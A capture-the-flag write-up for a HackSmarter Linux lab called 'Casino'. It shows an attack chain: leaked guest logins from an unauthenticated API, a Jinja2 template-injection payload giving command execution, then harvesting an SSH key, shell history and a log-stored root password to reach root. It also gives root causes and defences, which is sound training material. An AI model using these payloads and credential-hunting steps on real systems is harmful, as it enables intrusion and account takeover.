# Casino (Medium) - Linux

**HackSmarter lab:** https://www.hacksmarter.org/courses/cc04f9ec-35e3-4065-b972-9d0b84a7b371/take

> **Chain:** unauthenticated API leaks valid guest login pairs -> captive-portal login -> Jinja2 SSTI in a profile field -> RCE as `www-data` -> world-readable SSH key + shell history leak a `su` password -> a user in group `adm` reads a provisioning log that holds the root sync password -> root.
> Flags are per-deployment and read live - not published here.

## Recon: an unauthenticated status API leaks login material

The resort portal exposes a JSON status endpoint that needs no session:

```
$ curl -s "http://$T/api/v1/rooms/status?status=occupied"
[{"room_number":105,"last_name":"Smith", ...}, ...]
```

The captive portal authenticates a guest by **room number + last name** - exactly the pair the status API just handed out. This is a broken-access-control information leak feeding the auth.

## Foothold: SSTI in the profile "display name"

Logging in as a leaked guest (`105` / `Smith`) gives a portal session. The `/profile` field `display_name` is rendered straight back into a Jinja2 template on the POST response ("Welcome, X!") - a classic Server-Side Template Injection:

```
display_name = {{7*7}}      -> "Welcome, 49!"
```

Confirmed, so escalate to code execution with the standard `lipsum` global gadget, marker-delimiting the output so it is easy to carve out of the HTML:

```
display_name = {{ lipsum.__globals__.os.popen('echo ===;id;echo ===').read() }}
-> ===
   uid=33(www-data) gid=33(www-data) ...
   ===
```

The result renders on the **POST response** (not persisted / not on the later GET), so read it from the submit response directly.

## www-data -> david: a world-readable key and a leaky history

As `www-data`, user `george`'s home leaks two things:

```
$ ls -l /home/george/.ssh/id_rsa          # -rw-r--r--  (644, world-readable)
$ cat /home/george/.bash_history           # (644) ... leaks:  su david   +  david's password
```

The external `:22` is a different, key-only sshd (not this container), so an SSH-as-user attempt fails - escalate **in-container** instead. The history leaked `david`'s `su` password:

```
$ su david        # (via a pty helper); david is a member of group 'adm'
```

## david (group adm) -> root: a readable provisioning log

`david` is in group **`adm`**, which can read logs that are `root:adm` mode `640`:

```
$ id david                       # ... groups=...,adm
$ ls -l /var/log/provisioning.log  # -rw-r----- root adm
$ grep -i pass /var/log/provisioning.log
  ... root sync credential: <REDACTED>
$ su root        # root sync password -> /root/root.txt (root flag)
```

## Why it works / root cause

- An **unauthenticated status API returns the exact fields used as the login secret** - the whole foothold is a broken-object-level-authorization leak.
- **User input reflected into a template engine = SSTI -> RCE**; the `lipsum.__globals__` gadget reaches `os`.
- **File-permission hygiene:** a `644` private key and a `644` shell history expose secrets to any local user (here `www-data`).
- **Group `adm` is a privilege:** it reads system logs, and a provisioning log stored a plaintext root password.

## Defence

- Never return login-identifying fields from an unauthenticated endpoint; authenticate with a secret the client does not get handed.
- Never render user input through a template engine - treat template context as code; sandbox or escape.
- Lock down `~/.ssh` (`600`) and don't leave passwords in shell history; rotate the leaked ones.
- Don't write credentials to logs; restrict `adm` group membership; scrub provisioning output.
